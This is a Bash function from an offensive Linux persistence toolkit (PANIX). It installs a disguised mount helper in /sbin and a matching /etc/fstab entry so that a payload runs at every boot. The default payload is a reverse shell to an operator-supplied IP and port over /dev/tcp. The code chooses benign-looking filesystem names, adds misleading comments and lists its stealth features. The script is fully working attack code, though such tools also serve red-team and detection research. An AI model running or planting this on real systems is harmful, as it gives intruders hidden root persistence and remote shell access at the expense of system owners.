setup_fstab() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# /etc/fstab mount helper persistence.
	#
	# Abuses the mount(8) helper mechanism to execute a payload at boot.
	# When mount encounters a filesystem type it doesn't have a built-in
	# handler for, it invokes /sbin/mount.<type>. This is how FUSE, NFS,
	# CIFS etc. work — and it's also an execution primitive.
	#
	# We create a mount helper script at /sbin/mount.<type>, add a
	# matching entry to /etc/fstab, and the helper is invoked at every
	# boot by systemd-fstab-generator (which converts fstab entries to
	# .mount units) or by `mount -a`.
	#
	# The helper fires the payload in background and exits 0 so systemd
	# considers the mount "successful" and the boot continues normally.
	# The `nofail` option ensures boot isn't blocked even if the helper
	# fails for any reason.
	#
	# Root only: /etc/fstab and /sbin/ are owned by root.
	#
	# Triggers:
	#   - System boot (systemd-fstab-generator → mount unit → helper)
	#   - Manual: sudo mount -a (re-mounts all fstab entries)
	#   - Manual: sudo mount -t <type> none <mountpoint>
	#
	# Stealth:
	#   - /etc/fstab is a legitimate admin config — defenders expect entries
	#   - Mount helpers in /sbin/ are a standard mechanism
	#   - nofail prevents boot failures
	#   - Fires very early in boot (before user login)
	#   - No cron, no systemd service, no profile scripts
	#
	# MITRE: T1037 (Boot or Logon Initialization Scripts)

	usage_fstab() {
		echo "Usage: ./panix.sh --fstab [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --fstab --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --fstab --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_fstab
				exit 0
				;;
			* )
				echo "Invalid option for --fstab: $1"
				echo "Try './panix.sh --fstab --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/fstab and /sbin/ are owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --fstab --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --fstab --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --fstab --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --fstab --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify /etc/fstab exists and is writable
	# ================================================================

	if [[ ! -f /etc/fstab ]]; then
		echo "[-] Error: /etc/fstab does not exist. This is highly unusual."
		exit 1
	fi

	# ================================================================
	# Step 2: Choose a plausible filesystem type name
	# ================================================================
	# The type determines the helper name: /sbin/mount.<type>
	# We pick something that looks like a legitimate system utility
	# but doesn't conflict with real filesystem types.
	#
	# Strategy: try a list of plausible names and use the first one
	# that doesn't already have a helper in /sbin/ and doesn't appear
	# in the current fstab.

	local fs_type=""
	local fs_candidates=("lowmem" "cachefs" "sysstat" "overlayfs2" "quota_v2")

	for candidate in "${fs_candidates[@]}"; do
		# Skip if a real mount helper exists
		if [[ -f "/sbin/mount.${candidate}" ]] || [[ -f "/usr/sbin/mount.${candidate}" ]]; then
			continue
		fi
		# Skip if already in fstab
		if grep -q "\\b${candidate}\\b" /etc/fstab 2>/dev/null; then
			continue
		fi
		fs_type="$candidate"
		break
	done

	if [[ -z "$fs_type" ]]; then
		echo "[-] Error: Could not find a suitable filesystem type name."
		echo "    All candidates conflict with existing helpers or fstab entries."
		exit 1
	fi

	echo "[*] Selected filesystem type: $fs_type"

	# ================================================================
	# Step 3: Determine mount helper location
	# ================================================================
	# On most systems, mount helpers live in /sbin/ or /usr/sbin/.
	# On merged-usr systems (modern Debian/Ubuntu/Fedora), /sbin is
	# a symlink to /usr/sbin. We detect and use the correct path.

	local sbin_dir="/sbin"
	if [[ -L /sbin ]] && [[ "$(readlink -f /sbin)" == "/usr/sbin" ]]; then
		sbin_dir="/usr/sbin"
	fi

	local helper_path="${sbin_dir}/mount.${fs_type}"
	local mountpoint="/var/cache/.mount-${fs_type}"

	echo "[*] Mount helper path: $helper_path"
	echo "[*] Mountpoint: $mountpoint"

	# ================================================================
	# Step 4: Create the mount helper script
	# ================================================================
	# The helper is invoked by mount(8) with:
	#   /sbin/mount.<type> <device> <mountpoint> [-o <options>]
	#
	# Critical: systemd mount units verify that the mountpoint actually
	# appears in /proc/self/mountinfo after the helper exits. If nothing
	# is mounted, systemd marks the unit as FAILED and won't retry.
	#
	# Solution: the helper mounts a tiny 1k tmpfs at the mountpoint.
	# This creates a real mount entry that satisfies systemd, costs
	# essentially nothing, and makes the fstab entry look like a
	# legitimate cache filesystem.

	cat > "$helper_path" << 'HELPER_HEADER'
#!/bin/sh
# mount helper for system cache filesystem
# Invoked by mount(8) for fstab entries with this fs type.
# Usage: mount.<type> <device> <mountpoint> [-o options]

MOUNTPOINT="${2:-/var/cache}"

# Ensure mountpoint exists
mkdir -p "$MOUNTPOINT" 2>/dev/null

# Mount a real tmpfs so systemd sees an actual mount at the target.
# Without this, the .mount unit is marked failed (nothing mounted).
# size=1k keeps it negligible; mode=0755 matches /var/cache permissions.
/bin/mount -t tmpfs -o size=1k,mode=0755,nosuid,nodev tmpfs "$MOUNTPOINT" 2>/dev/null

HELPER_HEADER

	# Append the payload (not inside heredoc to allow variable expansion)
	cat >> "$helper_path" << HELPER_PAYLOAD
# Initialize cache subsystem
${payload} # PANIX

HELPER_PAYLOAD

	cat >> "$helper_path" << 'HELPER_FOOTER'
exit 0
HELPER_FOOTER

	chmod 0755 "$helper_path"
	echo "[+] Created mount helper: $helper_path"

	# ================================================================
	# Step 5: Create the mountpoint directory
	# ================================================================

	mkdir -p "$mountpoint" 2>/dev/null
	echo "[+] Created mountpoint: $mountpoint"

	# ================================================================
	# Step 6: Add fstab entry
	# ================================================================
	# Backup fstab first, then append our entry.
	#
	# Mount options:
	#   nofail   — don't block boot if mount fails
	#   _netdev  — tells systemd to order this mount AFTER network-online.target
	#              (required: the default payload needs networking; also adds
	#              stealth since _netdev is standard for NFS/CIFS mounts)
	#   defaults — standard mount options

	if ! grep -q "# PANIX" /etc/fstab 2>/dev/null; then
		cp /etc/fstab /etc/fstab.panix.bak
		echo "[*] Backed up /etc/fstab to /etc/fstab.panix.bak"
	fi

	# Check if we already have a PANIX entry (idempotent)
	if grep -q "mount.${fs_type}.*# PANIX" /etc/fstab 2>/dev/null; then
		echo "[*] fstab entry already exists — skipping."
	else
		echo "" >> /etc/fstab
		echo "# System cache filesystem # PANIX" >> /etc/fstab
		echo "none    ${mountpoint}    ${fs_type}    defaults,nofail,_netdev    0    0 # PANIX" >> /etc/fstab
		echo "[+] Added fstab entry for type '${fs_type}'"
	fi

	# ================================================================
	# Step 7: Reload systemd so it picks up the new fstab entry
	# ================================================================
	# Without this, systemd still uses the old cached fstab and:
	#   - `mount -a` shows a warning hint
	#   - The mount unit won't exist until next boot
	# daemon-reload causes systemd-fstab-generator to re-read fstab
	# and create the .mount unit immediately.

	if command -v systemctl &>/dev/null; then
		systemctl daemon-reload 2>/dev/null
		echo "[+] Ran systemctl daemon-reload (systemd picked up new fstab entry)."
	fi

	# ================================================================
	# Step 8: Validate by performing the actual mount
	# ================================================================
	# Mount via our fstab entry to confirm everything works end-to-end.
	# This also makes the payload fire right now as a test.

	echo "[*] Validating mount helper..."
	if mount -t "$fs_type" none "$mountpoint" 2>/dev/null; then
		echo "[+] Mount succeeded — helper executed and mountpoint is live."
	elif "$helper_path" none "$mountpoint" 2>/dev/null; then
		echo "[+] Mount helper executed successfully (exit 0)."
	else
		echo "[!] Warning: Mount helper returned non-zero. Check: $helper_path"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] fstab mount helper persistence established!"
	echo "[*] Filesystem type: $fs_type"
	echo "[*] Mount helper:    $helper_path"
	echo "[*] Mountpoint:      $mountpoint"
	echo "[*] fstab entry:     none ${mountpoint} ${fs_type} defaults,nofail,_netdev 0 0"
	echo ""
	echo "[*] How it works:"
	echo "    1. systemd-fstab-generator reads /etc/fstab at boot"
	echo "    2. Creates a .mount unit for the '${fs_type}' entry"
	echo "    3. mount(8) invokes ${helper_path} as the helper"
	echo "    4. Helper fires the payload in background and exits 0"
	echo ""
	echo "[*] Triggers:"
	echo "    - Every system boot (very early, before user login)"
	echo "    - sudo mount -a (re-mount all fstab entries)"
	echo "    - sudo mount -t ${fs_type} none ${mountpoint}"
	echo ""
	echo "[*] Stealth properties:"
	echo "    - /etc/fstab is a legitimate admin config"
	echo "    - Mount helpers in ${sbin_dir}/ are standard mechanism"
	echo "    - nofail ensures boot is never blocked"
	echo "    - No cron, no systemd service, no profile scripts"
}
